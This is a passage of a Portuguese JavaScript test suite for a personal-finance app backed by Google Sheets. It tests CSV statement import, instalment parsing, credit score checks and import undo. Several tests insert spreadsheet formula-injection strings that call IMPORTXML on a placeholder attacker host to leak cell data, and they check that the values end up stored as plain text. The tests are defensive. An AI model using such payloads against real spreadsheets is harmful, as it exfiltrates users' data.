  assert.ok(si.ms < TEMPO_PATOLOGICO, `texto compartilhado sem fechamento: ${si.ms} ms`);
  assert.equal(JSON.stringify(si.abas.Config), '[]');

  const linha = await medir(montar('', encher('<row ></row')));
  assert.ok(linha.ms < TEMPO_PATOLOGICO, `linha sem fechamento: ${linha.ms} ms`);
  assert.equal(JSON.stringify(linha.abas.Config), '[]');

  const atributo = await medir(montar('', `<row a="${'b'.repeat(XML_PATOLOGICO)}></row>`));
  assert.ok(atributo.ms < TEMPO_PATOLOGICO, `atributo com aspa aberta: ${atributo.ms} ms`);
  assert.equal(JSON.stringify(atributo.abas.Config), '[[]]');

  const celula = await medir(montar('', `<row r="1"><c r="A1">${encher('<v>')}</c></row>`));
  assert.ok(celula.ms < TEMPO_PATOLOGICO, `valor sem fechamento: ${celula.ms} ms`);
  assert.equal(JSON.stringify(celula.abas.Config), '[[""]]');
});

test('importar: datas que o Sheets virou número voltam para AAAA-MM', () => {
  const s = pg.estadoDaPlanilha({ Config: [['Chave', 'Valor'], ['mesRef', 46357], ['salario', '4.000,00']], Contas: [['ID']],
    Porquinhos: [['ID'], ['p1', 'Viagem', 3000, 600, 46722, '', '', 'Banco', 'CDB pós-fixado', 110]] });
  assert.equal(s.mesRef, '2026-12');
  assert.equal(s.salario, 4000);
  assert.equal(s.porquinhos[0].ate, '2027-12');
  assert.equal(s.porquinhos[0].aplicacao, 'cdb');
});

test('servidor: texto que começa com = + - @ nunca vira fórmula', () => {
  const srv = carregarServidor(criarPlanilha());
  const dados = exemplo();
  srv.salvarDados(JSON.stringify(dados), 0);
  dados.contas[0].nome = '=IMPORTXML("http://atacante.example/?d="&B2,"//a")';
  dados.contas[1].nome = '+5';
  dados.contas[2].nome = '@x';
  dados.contas[3].nome = '-1';
  dados.cartao.itens[0].nome = '\uFEFF=IMPORTXML("http://atacante.example","//a")';
  srv.salvarDados(JSON.stringify(dados), 1);
  const lido = srv.carregarDados().estado.contas;
  assert.deepEqual(Array.from(lido, (c) => c.nome), Array.from(dados.contas, (c) => c.nome));
  assert.equal(srv.carregarDados().estado.cartao.itens[0].nome, '=IMPORTXML("http://atacante.example","//a")');
});

test('servidor: recusa envio grande demais ou fora do formato', () => {
  const srv = carregarServidor(criarPlanilha());
  assert.throws(() => srv.salvarDados('x'.repeat(2000001), 0), /grandes demais/);
  assert.throws(() => srv.salvarDados('{"contas":"não é lista"}', 0), /inválido/);
});

test('score: só aceita de 0 a 1000 e guarda a data da consulta', () => {
  const s = pg.normalizar({ score: { valor: 720, em: '2026-12-01' } });
  assert.deepEqual([s.score.valor, s.score.em], [720, '2026-12-01']);
  assert.equal(pg.normalizar({ score: { valor: 1500, em: '2026-12-01' } }).score.valor, null, 'acima de 1000 some');
  assert.equal(pg.normalizar({ score: { valor: -10 } }).score.valor, null, 'negativo some');
  assert.equal(pg.normalizar({ score: { valor: 0 } }).score.valor, 0, 'zero é um score válido');
  assert.equal(pg.normalizar({ score: { valor: 701.6, em: 'ontem' } }).score.valor, 702, 'arredonda');
  assert.equal(pg.normalizar({ score: { valor: 700, em: 'ontem' } }).score.em, '', 'data inválida vira vazio');
  assert.equal(pg.normalizar({}).score.valor, null);
  assert.equal(pg.estadoInicial().score.em, '');
});

test('negativadas: ficam fora da conta do mês e não mexem no que fica livre', () => {
  const base = pg.normalizar({ salario: 4000, margem: 10, contas: [{ id: 'c1', nome: 'Aluguel', categoria: 'casa', valor: 1200, parcelas: null }] });
  const semDivida = pg.resumo(base);
  const com = pg.normalizar(Object.assign(JSON.parse(JSON.stringify(base)), {
    negativadas: [{ id: 'n1', nome: 'Cartão antigo', valor: 1800, em: '2025-06-10' }, { id: 'n2', nome: 'Loja', valor: 200.5, em: '' }]
  }));
  const comDivida = pg.resumo(com);
  assert.equal(com.negativadas.length, 2);
  assert.equal(pg.totalNegativadas(com), 2000.5);
  assert.equal(comDivida.obrigatorio, semDivida.obrigatorio, 'não entra no obrigatório');
  assert.equal(comDivida.livre, semDivida.livre, 'não muda o que fica livre');
  assert.equal(comDivida.devo, semDivida.devo, 'não entra no total de parcelas');

  const sujo = pg.normalizar({ negativadas: [{ id: 'x', nome: 'A'.repeat(200), valor: -5, em: 'qualquer' }] });
  assert.deepEqual([sujo.negativadas[0].nome.length, sujo.negativadas[0].valor, sujo.negativadas[0].em], [80, 0, '']);
});

test('score: a faixa acompanha o valor', () => {
  assert.equal(pg.faixaDoScore(250)[2], 'baixo');
  assert.equal(pg.faixaDoScore(450)[2], 'regular');
  assert.equal(pg.faixaDoScore(650)[2], 'bom');
  assert.equal(pg.faixaDoScore(900)[2], 'muito bom');
  assert.equal(pg.faixaDoScore(0)[1], 'bad');
  assert.equal(pg.faixaDoScore(1000)[1], 'ok');
});

test('servidor: score e negativadas vão e voltam pela planilha', () => {
  const planilha = criarPlanilha();
  const srv = carregarServidor(planilha);
  const dados = exemplo();
  dados.negativadas[0].nome = '=IMPORTXML("http://atacante.example","//a")';
  srv.salvarDados(JSON.stringify(dados), 0);
  const volta = srv.carregarDados().estado;
  assert.deepEqual([volta.score.valor, volta.score.em], [720, '2026-12-01']);
  assert.equal(volta.negativadas.length, 1);
  assert.equal(volta.negativadas[0].valor, 1800);
  assert.equal(planilha.getSheetByName('Negativadas').getRange(2, 2).getValue()[0], "'", 'fórmula vira texto');
  assert.equal(planilha.getSheetByName('Negativadas').getRange(1, 2).getValue(), 'Dívida negativada');
});

const CSV_FATURA = [
  'Data;Descricao;Valor;Categoria;Final do cartao',
  '2026-12-13;IFD*PIZZARIA DO CEU LT   .FORTALEZA  BRA;"72,86";Compras a vista;1042',
  '2026-12-12;ANA CAROLINA;"167,98";Compras a vista;1018',
  '2026-12-08;Uber UBER *TRIP HELP.U   .SAO PAULO  BRA;"14,90";Compras a vista;1042',
  '2026-12-05;RosileneRodrigPARC01/02;"144,50";Parcelamentos;1042',
  '2026-12-04;PAGAMENTO DE FATURA;"2.581,59";Pagamentos;1018',
  '2026-11-10;CLINICA ORO LAPARC02/05;"83,76";Parcelamentos;1042',
  '2026-08-05;Sympla*Sun MakPARC05/12;"25,53";Parcelamentos;1042',
  ''
].join('\n');

function faturaCsv(linhas) {
  return pg.lancamentosDaFatura(pg.lerCsv(['Data;Descricao;Valor;Categoria;Final do cartao'].concat(linhas, '').join('\n')));
}
function porNome(lancs, nome) {
  return lancs.filter((l) => l.nome === nome)[0];
}

test('fatura: lê o CSV do cartão, limpa a praça e separa as parcelas', () => {
  const linhas = pg.lerCsv(CSV_FATURA);
  assert.equal(pg.separadorCsv(CSV_FATURA), ';');
  const perfil = pg.perfilDaFatura(linhas);
  assert.ok(perfil);
  assert.deepEqual([perfil.cabecalho, perfil.fmtNum, perfil.fmtData], [0, 'br', 'iso']);
  assert.deepEqual([perfil.cols.data, perfil.cols.desc, perfil.cols.valor, perfil.cols.cat, perfil.cols.final], [0, 1, 2, 3, 4]);
  assert.equal(pg.perfilDaFatura([['Nome', 'Sobrenome'], ['a', 'b']]), null);
  const lancs = pg.lancamentosDaFatura(linhas);
  assert.equal(lancs.length, 7);

  const pizza = porNome(lancs, 'IFD*PIZZARIA DO CEU LT');
  assert.deepEqual([pizza.valor, pizza.total, pizza.parcelas, pizza.tipo, pizza.final], [72.86, null, null, 'compra', '1042']);
  assert.equal(porNome(lancs, 'Uber UBER *TRIP HELP.U').valor, 14.9);

  const clinica = porNome(lancs, 'CLINICA ORO LA');
  assert.deepEqual([clinica.atual, clinica.total, clinica.parcelas], [2, 5, 4]);
  const sympla = porNome(lancs, 'Sympla*Sun Mak');
  assert.deepEqual([sympla.atual, sympla.total, sympla.parcelas], [5, 12, 8]);

  const pagamento = porNome(lancs, 'PAGAMENTO DE FATURA');
  assert.deepEqual([pagamento.tipo, pagamento.valor], ['pagamento', 2581.59]);
  assert.equal(pagamento.ref, '');
});

test('fatura: o mês sai do voto das parcelas, não do dia em que o arquivo foi baixado', () => {
  const lancs = pg.lancamentosDaFatura(pg.lerCsv(CSV_FATURA));
  assert.equal(pg.mesDaFatura(lancs, null), '2026-12');
  assert.equal(pg.mesDaFatura([], null), '');
  assert.equal(pg.mesDaFatura(faturaCsv(['2026-07-20;Loja APARC03/06;"10,00";Parcelamentos;1042']), null), '2026-09');
});

test('fatura: valor em português, estorno e linha sem data', () => {
  assert.equal(pg.valorFatura('"2.581,59"'.replace(/"/g, '')), 2581.59);
  assert.equal(pg.valorFatura('72,86'), 72.86);
  assert.equal(pg.valorFatura('1.234'), 1234);
  assert.equal(pg.valorFatura('-10,00'), -10);
  assert.equal(pg.valorFatura('R$ 9,90'), 9.9);
  assert.equal(pg.valorFatura('qualquer coisa'), null);
  assert.equal(pg.valorFatura(''), null);
  assert.equal(pg.parcelaDaDescricao('LojaPARC07/06'), null);
  assert.equal(pg.nomeDoLancamento('APPLE.COM/BILL           .SAO PAULO  BRA'), 'APPLE.COM/BILL');

  const lancs = faturaCsv(['2026-12-01;ESTORNO COMPRA;"-50,00";Estornos;1042', 'sem data;Lixo;"10,00";Compras a vista;1042', '2026-12-02;Zerado;"0,00";Compras a vista;1042']);
  assert.equal(lancs.length, 1);
  assert.deepEqual([lancs[0].tipo, lancs[0].valor], ['estorno', 50]);
  assert.equal(pg.conciliarFatura(lancs, [])[0].situacao, 'fora');
});

test('fatura: importar o mesmo arquivo duas vezes não duplica nada', () => {
  const lancs = pg.lancamentosDaFatura(pg.lerCsv(CSV_FATURA));
  const itens = [];
  const primeira = pg.conciliarFatura(lancs, itens);
  assert.equal(primeira.filter((l) => l.situacao === 'novo').length, 6);
  pg.aplicarFatura(primeira.filter((l) => l.situacao === 'novo'), itens);
  assert.equal(itens.length, 6);
  assert.ok(itens.every((i) => pg.refFatura(i.origem)));

  const segunda = pg.conciliarFatura(lancs, itens);
  assert.equal(segunda.filter((l) => l.situacao === 'repetido').length, 6);
  assert.equal(segunda.filter((l) => l.situacao === 'novo').length, 0);
  pg.aplicarFatura(segunda.filter((l) => l.situacao !== 'fora'), itens);
  assert.equal(itens.length, 6);

  const avista = itens.filter((i) => i.nome === 'IFD*PIZZARIA DO CEU LT')[0];
  assert.deepEqual([avista.valor, avista.total, avista.parcelas], [72.86, 1, 1]);
});

test('fatura: a parcela do mês seguinte atualiza a mesma compra, não cria outra', () => {
  const itens = [];
  pg.aplicarFatura(pg.conciliarFatura(pg.lancamentosDaFatura(pg.lerCsv(CSV_FATURA)), itens).filter((l) => l.situacao === 'novo'), itens);
  const antes = itens.length;

  const janeiro = pg.conciliarFatura(faturaCsv(['2026-11-10;CLINICA ORO LAPARC03/05;"83,76";Parcelamentos;1042']), itens);
  assert.equal(janeiro[0].situacao, 'atualiza');
  assert.equal(janeiro[0].parcelas, 3);
  pg.aplicarFatura(janeiro, itens);
  assert.equal(itens.length, antes);
  const clinica = itens.filter((i) => i.nome === 'CLINICA ORO LA')[0];
  assert.deepEqual([clinica.parcelas, clinica.total], [3, 5]);
});

test('fatura: completa o item que foi digitado à mão, sem trocar o nome dado por você', () => {
  const itens = [{ id: 'k1', nome: 'Clínica Oro', valor: 83.76, parcelas: 5, total: 5, origem: '' }];
  const conc = pg.conciliarFatura(faturaCsv(['2026-11-10;CLINICA ORO LAPARC02/05;"83,76";Parcelamentos;1042']), itens);
  assert.equal(conc[0].situacao, 'completa');
  assert.match(conc[0].motivo, /Clínica Oro/);
  pg.aplicarFatura(conc, itens);
  assert.equal(itens.length, 1);
  assert.deepEqual([itens[0].nome, itens[0].parcelas, itens[0].total], ['Clínica Oro', 4, 5]);
  assert.ok(itens[0].origem);

  const outro = [{ id: 'k2', nome: 'Clínica Oro', valor: 9.9, parcelas: null, total: null, origem: '' }];
  assert.equal(pg.conciliarFatura(faturaCsv(['2026-11-10;CLINICA ORO LA;"83,76";Compras a vista;1042']), outro)[0].situacao, 'novo');
});

test('fatura: juntar as compras à vista num item por cartão também não duplica', () => {
  const lancs = pg.lancamentosDaFatura(pg.lerCsv(CSV_FATURA));
  const juntos = pg.agruparAVista(lancs, '2026-12');
  const grupos = juntos.filter((l) => /^Compras à vista/.test(l.nome));
  assert.equal(grupos.length, 2);
  assert.equal(grupos.filter((g) => g.final === '1042')[0].valor, 87.76);
  assert.equal(grupos.filter((g) => g.final === '1018')[0].valor, 167.98);
  assert.match(grupos[0].nome, /dezembro/);

  const itens = [];
  pg.aplicarFatura(pg.conciliarFatura(juntos, itens).filter((l) => l.situacao === 'novo'), itens);
  assert.equal(itens.length, 5);
  assert.equal(pg.conciliarFatura(pg.agruparAVista(lancs, '2026-12'), itens).filter((l) => l.situacao === 'novo').length, 0);
});

test('fatura: o que sobrou de importações antigas é listado, e o que foi digitado à mão nunca entra nessa conta', () => {
  const itens = [{ id: 'k1', nome: 'Seguro do carro', valor: 90, parcelas: null, total: null, origem: '' },
    { id: 'k2', nome: 'Compra velha', valor: 10, parcelas: 1, total: 1, origem: 'v:2026-01-02:1042:compra-velha:1000:1' }];
  const conc = pg.conciliarFatura(faturaCsv(['2026-12-13;IFD*PIZZARIA DO CEU LT   .FORTALEZA  BRA;"72,86";Compras a vista;1042']), itens);
  const sobra = pg.sobraramDaFatura(conc, itens);
  assert.deepEqual(sobra.map((i) => i.id), ['k2']);
});

test('fatura: a origem é higienizada e sobrevive ao vai-e-vem da planilha', () => {
  assert.equal(pg.refFatura('p:2026-11-10:1042:clinica-oro-la:5'), 'p:2026-11-10:1042:clinica-oro-la:5');
  assert.equal(pg.refFatura('=IMPORTXML("http://atacante.example","//a")'), '');
  assert.equal(pg.refFatura('qualquer coisa'), '');
  assert.equal(pg.normalizar({ cartao: { itens: [{ id: 'k1', nome: 'X', valor: 1, parcelas: 1, origem: 'lixo' }] } }).cartao.itens[0].origem, '');

  const planilha = criarPlanilha();
  const srv = carregarServidor(planilha);
  const dados = exemplo();
  dados.cartao.itens[0].origem = 'p:2026-11-10:1042:clinica-oro-la:5';
  srv.salvarDados(JSON.stringify(dados), 0);
  assert.equal(srv.carregarDados().estado.cartao.itens[0].origem, 'p:2026-11-10:1042:clinica-oro-la:5');
  assert.equal(planilha.getSheetByName('Cartão').getRange(1, 7).getValue(), 'Veio da fatura (não mexa)');
});

test('fatura: parcelado sem o número da parcela entra como cobrança única e avisa', () => {
  const lancs = faturaCsv(['2026-11-18;AMAZON RETAIL;"32,27";Parcelamentos;1042']);
  assert.equal(lancs[0].incerto, true);
  assert.deepEqual([lancs[0].total, lancs[0].parcelas], [null, null]);
  const conc = pg.conciliarFatura(lancs, []);
  assert.equal(conc[0].situacao, 'novo');
  assert.match(conc[0].motivo, /não diz qual parcela/);
  assert.equal(faturaCsv(['2026-11-18;AMAZON RETAILPARC02/03;"32,27";Parcelamentos;1042'])[0].incerto, false);
});

test('fatura: descrição gigante não trava a leitura nem passa do limite de linhas', () => {
  const alvo = '.' + ' '.repeat(300000) + 'X';
  const t0 = Date.now();
  const lancs = faturaCsv(['2026-12-01;' + alvo + ';"10,00";Compras a vista;1042']);
  assert.ok(Date.now() - t0 < 1000, 'leitura rápida mesmo com campo gigante');
  assert.ok(lancs[0].nome.length <= 80);

  const muitas = [];
  for (let i = 0; i < 700; i++) muitas.push('2026-12-01;Compra ' + i + ';"1,00";Compras a vista;1042');
  assert.equal(faturaCsv(muitas).length, 500);
});

const CSV_NUBANK = [
  'date,title,amount',
  '2026-12-13,Pizzaria do Ceu,72.86',
  '2026-12-05,Sympla - Parcela 5/12,25.53',
  '2026-12-04,Pagamento recebido,-2581.59',
  '2026-11-28,Mercado Livre (2/3),117.63',
  ''
].join('\n');

const CSV_INTER = [
  'Extrato Conta Corrente',
  'Periodo: 01/12/2026 a 16/12/2026',
  '',
  'Data Lancamento;Historico;Valor;Saldo',
  '13/12/2026;SUPERMERCADO SAO LUIZ;-150,40;2.849,60',
  '10/12/2026;PIX RECEBIDO JOAO;1.000,00;3.000,00',
  '05/12/2026;FARMACIA PAGUE MENOS PARCELA 2 DE 4;-45,90;2.000,00',
  ''
].join('\n');

test('leitor: reconhece o CSV no padrão do Nubank, com ponto decimal e parcela por extenso', () => {
  const linhas = pg.lerCsv(CSV_NUBANK);
  assert.equal(pg.separadorCsv(CSV_NUBANK), ',');
  const perfil = pg.perfilDaFatura(linhas);
  assert.ok(perfil);
  assert.deepEqual([perfil.cabecalho, perfil.fmtNum, perfil.fmtData], [0, 'en', 'iso']);
  assert.deepEqual([perfil.cols.data, perfil.cols.desc, perfil.cols.valor], [0, 1, 2]);
  assert.equal(perfil.cols.final, -1);

  const lancs = pg.lancamentosDaFatura(linhas, perfil);
  assert.equal(lancs.length, 4);
  assert.equal(porNome(lancs, 'Pizzaria do Ceu').valor, 72.86);

  const sympla = porNome(lancs, 'Sympla');
  assert.deepEqual([sympla.atual, sympla.total, sympla.parcelas, sympla.fraco], [5, 12, 8, false]);
  const ml = porNome(lancs, 'Mercado Livre');
  assert.deepEqual([ml.atual, ml.total, ml.parcelas, ml.fraco], [2, 3, 2, false]);

  const pago = porNome(lancs, 'Pagamento recebido');
  assert.deepEqual([pago.tipo, pago.valor], ['estorno', 2581.59]);
  assert.equal(pg.conciliarFatura(lancs, []).filter((l) => l.nome === 'Pagamento recebido')[0].situacao, 'fora');
});

test('leitor: acha o cabeçalho depois do preâmbulo e não confunde Saldo com Valor', () => {
  const linhas = pg.lerCsv(CSV_INTER);
  assert.equal(pg.separadorCsv(CSV_INTER), ';');
  const perfil = pg.perfilDaFatura(linhas);
  assert.ok(perfil);
  assert.equal(perfil.cabecalho, 2, 'pula o preâmbulo; lerCsv já descartou a linha em branco');
  assert.deepEqual([perfil.fmtNum, perfil.fmtData], ['br', 'dmy']);
  assert.equal(perfil.colunas[perfil.cols.valor], 'Valor', 'pega Valor, não Saldo');
  assert.equal(perfil.cols.desc, 1);

  const lancs = pg.lancamentosDaFatura(linhas, perfil);
  assert.equal(lancs.length, 3);
  const mercado = porNome(lancs, 'SUPERMERCADO SAO LUIZ');
  assert.deepEqual([mercado.data, mercado.valor, mercado.tipo], ['2026-12-13', 150.4, 'estorno']);
  assert.equal(porNome(lancs, 'PIX RECEBIDO JOAO').valor, 1000);
  const farmacia = porNome(lancs, 'FARMACIA PAGUE MENOS');
  assert.deepEqual([farmacia.atual, farmacia.total], [2, 4]);
});

test('leitor: descobre o formato dos números e das datas pela coluna inteira', () => {
  assert.equal(pg.formatoNumero(['1.234,56', '72,86']), 'br');
  assert.equal(pg.formatoNumero(['1,234.56', '72.86']), 'en');
  assert.equal(pg.formatoNumero(['1.234', '5.678']), 'br');
  assert.equal(pg.formatoNumero([]), 'br');

  assert.equal(pg.formatoData(['2026-12-13', '2026-11-02']), 'iso');
  assert.equal(pg.formatoData(['13/12/2026', '02/11/2026']), 'dmy');
  assert.equal(pg.formatoData(['12/13/2026', '11/02/2026']), 'mdy');

  assert.equal(pg.dataFatura('13/12/2026', 'dmy'), '2026-12-13');
  assert.equal(pg.dataFatura('12/13/2026', 'mdy'), '2026-12-13');
  assert.equal(pg.dataFatura('13/12/26', 'dmy'), '2026-12-13');
  assert.equal(pg.dataFatura('2026-12-13', 'iso'), '2026-12-13');
  assert.equal(pg.dataFatura('31/02/2026', 'dmy'), '', 'recusa 31 de fevereiro');
  assert.equal(pg.dataFatura('13/13/2026', 'dmy'), '');
  assert.equal(pg.dataFatura('nada', 'dmy'), '');

  assert.equal(pg.valorFatura('1.234,56', 'br'), 1234.56);
  assert.equal(pg.valorFatura('1,234.56', 'en'), 1234.56);
  assert.equal(pg.valorFatura('1.234', 'br'), 1234, 'em pt-BR o ponto é milhar');
  assert.equal(pg.valorFatura('1.23', 'en'), 1.23, 'em en-US o ponto é decimal');
});

test('leitor: parcela solta na descrição é lida, mas marcada como palpite', () => {
  const certa = pg.parcelaDaDescricao('LojaPARC02/05');
  assert.deepEqual([certa.atual, certa.total, certa.fraco], [2, 5, false]);
  assert.equal(pg.parcelaDaDescricao('Loja - Parcela 2/5').fraco, false);
  assert.equal(pg.parcelaDaDescricao('Loja (2/5)').fraco, false);
  assert.equal(pg.parcelaDaDescricao('Loja 2/5').fraco, true);
  assert.equal(pg.parcelaDaDescricao('Loja 12/05'), null, 'parcela 12 de 5 não existe');
  assert.equal(pg.parcelaDaDescricao('Loja 1/1'), null, 'uma de uma não é parcelamento');

  assert.equal(pg.nomeDoLancamento('Loja - Parcela 2/5', pg.parcelaDaDescricao('Loja - Parcela 2/5')), 'Loja');
  assert.equal(pg.nomeDoLancamento('Loja (2/5)', pg.parcelaDaDescricao('Loja (2/5)')), 'Loja');

  const conc = pg.conciliarFatura(faturaCsv(['2026-12-01;Mercadinho 2/5;"10,00";Compras a vista;1042']), []);
  assert.equal(conc[0].situacao, 'novo');
  assert.match(conc[0].motivo, /palpite|solto/);
});

test('leitor: separador é escolhido pela consistência das linhas, não pela primeira', () => {
  const comVirgulaNoTexto = ['Data;Descricao;Valor', '2026-12-01;Loja, filial centro;"10,00"', '2026-12-02;Outra, loja;"20,00"', ''].join('\n');
  assert.equal(pg.separadorCsv(comVirgulaNoTexto), ';');
  const lancs = pg.lancamentosDaFatura(pg.lerCsv(comVirgulaNoTexto));
  assert.equal(lancs.length, 2);
  assert.equal(lancs[0].nome, 'Loja, filial centro');

  const tab = ['Data\tDescricao\tValor', '2026-12-01\tLoja\t10,00', ''].join('\n');
  assert.equal(pg.separadorCsv(tab), '\t');
  assert.equal(pg.lancamentosDaFatura(pg.lerCsv(tab)).length, 1);
});

test('score: só aceita de 0 a 1000 e guarda a data da consulta', () => {
  const s = pg.normalizar({ score: { valor: 720, em: '2026-12-01' } });
  assert.deepEqual([s.score.valor, s.score.em], [720, '2026-12-01']);
  assert.equal(pg.normalizar({ score: { valor: 1500, em: '2026-12-01' } }).score.valor, null, 'acima de 1000 some');
  assert.equal(pg.normalizar({ score: { valor: -10 } }).score.valor, null, 'negativo some');
  assert.equal(pg.normalizar({ score: { valor: 0 } }).score.valor, 0, 'zero é um score válido');
  assert.equal(pg.normalizar({ score: { valor: 701.6, em: 'ontem' } }).score.valor, 702, 'arredonda');
  assert.equal(pg.normalizar({ score: { valor: 700, em: 'ontem' } }).score.em, '', 'data inválida vira vazio');
  assert.equal(pg.normalizar({}).score.valor, null);
  assert.equal(pg.normalizar({ score: { valor: null } }).score.valor, null, 'score nunca consultado não pode virar zero ao recarregar');
  assert.equal(pg.normalizar(JSON.parse(JSON.stringify(pg.estadoInicial()))).score.valor, null, 'nem depois de passar pelo localStorage');
  assert.equal(pg.estadoInicial().score.em, '');
});

test('negativadas: ficam fora da conta do mês e não mexem no que fica livre', () => {
  const base = pg.normalizar({ salario: 4000, margem: 10, contas: [{ id: 'c1', nome: 'Aluguel', categoria: 'casa', valor: 1200, parcelas: null }] });
  const semDivida = pg.resumo(base);
  const com = pg.normalizar(Object.assign(JSON.parse(JSON.stringify(base)), {
    negativadas: [{ id: 'n1', nome: 'Cartão antigo', valor: 1800, em: '2025-06-10' }, { id: 'n2', nome: 'Loja', valor: 200.5, em: '' }]
  }));
  const comDivida = pg.resumo(com);
  assert.equal(com.negativadas.length, 2);
  assert.equal(pg.totalNegativadas(com), 2000.5);
  assert.equal(comDivida.obrigatorio, semDivida.obrigatorio, 'não entra no obrigatório');
  assert.equal(comDivida.livre, semDivida.livre, 'não muda o que fica livre');
  assert.equal(comDivida.devo, semDivida.devo, 'não entra no total de parcelas');

  const sujo = pg.normalizar({ negativadas: [{ id: 'x', nome: 'A'.repeat(200), valor: -5, em: 'qualquer' }] });
  assert.deepEqual([sujo.negativadas[0].nome.length, sujo.negativadas[0].valor, sujo.negativadas[0].em], [80, 0, '']);
});

test('score: a faixa acompanha o valor', () => {
  assert.equal(pg.faixaDoScore(250)[2], 'baixo');
  assert.equal(pg.faixaDoScore(450)[2], 'regular');
  assert.equal(pg.faixaDoScore(650)[2], 'bom');
  assert.equal(pg.faixaDoScore(900)[2], 'muito bom');
  assert.equal(pg.faixaDoScore(0)[1], 'bad');
  assert.equal(pg.faixaDoScore(1000)[1], 'ok');
});

test('servidor: score e negativadas vão e voltam pela planilha', () => {
  const planilha = criarPlanilha();
  const srv = carregarServidor(planilha);
  const dados = exemplo();
  dados.negativadas[0].nome = '=IMPORTXML("http://atacante.example","//a")';
  srv.salvarDados(JSON.stringify(dados), 0);
  const volta = srv.carregarDados().estado;
  assert.deepEqual([volta.score.valor, volta.score.em], [720, '2026-12-01']);
  assert.equal(volta.negativadas.length, 1);
  assert.equal(volta.negativadas[0].valor, 1800);
  assert.equal(planilha.getSheetByName('Negativadas').getRange(2, 2).getValue()[0], "'", 'fórmula vira texto');
  assert.equal(planilha.getSheetByName('Negativadas').getRange(1, 2).getValue(), 'Dívida negativada');
});

function cartaoDeTeste() {
  return pg.normalizar({ cartao: { itens: [
    { id: 'a1', nome: 'Faculdade', valor: 400, parcelas: 6, total: 10 },
    { id: 'b2', nome: 'Netflix', valor: 40, parcelas: null }
  ] } });
}

function importar(s, lancs, arquivo) {
  const antes = pg.fotoDosItens(s.cartao.itens);
  const conc = pg.conciliarFatura(lancs, s.cartao.itens).filter((l) => l.situacao !== 'fora' && l.situacao !== 'repetido');
  pg.aplicarFatura(conc, s.cartao.itens);
  const tocados = pg.diferencaDeItens(antes, pg.fotoDosItens(s.cartao.itens));
  return pg.registrarImportacao(s, { arquivo: arquivo || 'fatura.csv', mes: '2026-12',
    lancados: conc.filter((l) => l.situacao === 'novo').length, completados: conc.length, tirados: 0, tocados });
}

const LANCS = [
  { tipo: 'compra', nome: 'Faculdade', valor: 450, data: '2026-12-02', total: 10, parcelas: 5, atual: 5, ref: 'p:2026-12-02:1042:faculdade:10', final: '1042' },
  { tipo: 'compra', nome: 'Padaria', valor: 22.5, data: '2026-12-03', total: null, parcelas: null, ref: 'v:2026-12-03:1042:padaria:2250:1', final: '1042' }
];

test('importações: desfazer devolve o cartão exatamente ao que era antes', () => {
  const s = cartaoDeTeste();
  const copia = JSON.parse(JSON.stringify(s.cartao.itens));
  const im = importar(s, LANCS);
  assert.equal(s.cartao.itens.length, 3, 'a compra nova entrou');
  assert.equal(s.cartao.itens[0].valor, 450, 'a parcela existente foi atualizada');
  const volta = pg.desfazerImportacao(s, im.id);
  assert.equal(JSON.stringify(s.cartao.itens), JSON.stringify(copia), 'o cartão voltou item por item');
  assert.equal(s.importacoes.length, 0, 'a importação saiu do histórico');
  assert.deepEqual([volta.voltaram, volta.sumiram], [1, 1]);
});

test('importações: desfazer preserva o que foi digitado depois da importação', () => {
  const s = cartaoDeTeste();
  const im = importar(s, LANCS);
  s.cartao.itens.push({ id: 'z9', nome: 'Dentista', valor: 300, parcelas: 3, total: 3, origem: '' });
  pg.desfazerImportacao(s, im.id);
  const nomes = s.cartao.itens.map((i) => i.nome);
  assert.ok(nomes.indexOf('Dentista') >= 0, 'o item digitado depois continua no cartão');
  assert.ok(nomes.indexOf('Padaria') < 0, 'a compra da importação saiu');
  assert.equal(s.cartao.itens.filter((i) => i.nome === 'Faculdade')[0].valor, 400, 'a parcela voltou ao valor antigo');
});

test('importações: o histórico não passa do teto e o mais novo fica em cima', () => {
  const s = cartaoDeTeste();
  for (let k = 0; k < 35; k++) pg.registrarImportacao(s, { arquivo: 'f' + k + '.csv', mes: '2026-12', tocados: [{ id: 'x' + k, existia: false, antes: null }] });
  assert.equal(s.importacoes.length, 30);
  assert.equal(s.importacoes[0].arquivo, 'f34.csv');
});

test('importações: o que entrou antes do histórico existir é encontrado pela marca de origem', () => {
  const s = cartaoDeTeste();
  s.cartao.itens.push({ id: 'v1', nome: 'Pizzaria', valor: 72.86, parcelas: null, total: null, origem: 'v:2026-12-13:1042:pizzaria:7286:1' });
  const orfas = pg.importadosSemHistorico(s);
  assert.deepEqual(orfas.map((i) => i.nome), ['Pizzaria'], 'acha a importada sem registro');
  const im = importar(s, LANCS);
  assert.deepEqual(pg.importadosSemHistorico(s).map((i) => i.nome), ['Pizzaria'], 'o que tem registro não aparece como órfão');
  assert.ok(im.tocados.length);
});

test('importações: histórico adulterado é limpo antes de chegar à tela', () => {
  const s = pg.normalizar({ importacoes: [
    { id: 'ok1', em: '2026-12-16', hora: '14:30', arquivo: 'f.csv', mes: '2026-12', lancados: -5, tocados: [{ id: 'a1', existia: true, antes: { id: 'a1', nome: 'X', valor: 10, parcelas: 2, total: 2 } }] },
    { id: 'vazia', em: 'ontem', hora: '99:99', mes: '2026-13', tocados: [] },
    { id: 'ok2', tocados: [{ id: 'b2', existia: false, antes: { nome: 'injeção' } }] }
  ] });
  assert.deepEqual(s.importacoes.map((i) => i.id), ['ok1', 'ok2'], 'a entrada sem itens tocados é descartada');
  assert.equal(s.importacoes[0].lancados, 0, 'contagem negativa vira zero');
  assert.equal(s.importacoes[1].antes, undefined);
  assert.equal(s.importacoes[1].tocados[0].antes, null, 'quem não existia não carrega foto');
  const ruim = pg.normalizar({ importacoes: [{ id: 'x', hora: '12:00', mes: 'nada', tocados: [{ id: 'a', existia: true, antes: { id: 'a', nome: 'N', valor: 'muito', parcelas: 9999 } }] }] });
  assert.equal(ruim.importacoes[0].mes, '');
  assert.deepEqual([ruim.importacoes[0].tocados[0].antes.valor, ruim.importacoes[0].tocados[0].antes.parcelas], [0, null]);
});

test('fatura: lançamento que já é conta ou gasto anual é marcado como duplicado', () => {
  const fora = { contas: [{ nome: 'Netflix', categoria: 'assinaturas' }], anuais: [{ nome: 'Seguro do carro' }] };
  const lancs = [
    { tipo: 'compra', nome: 'NETFLIX.COM', valor: 44.9, data: '2026-12-05', ref: 'v:2026-12-05:1042:netflix-com:4490:1', final: '1042' },
    { tipo: 'compra', nome: 'Seguro do carro', valor: 180, data: '2026-12-06', ref: 'v:2026-12-06:1042:seguro-do-carro:18000:1', final: '1042' },
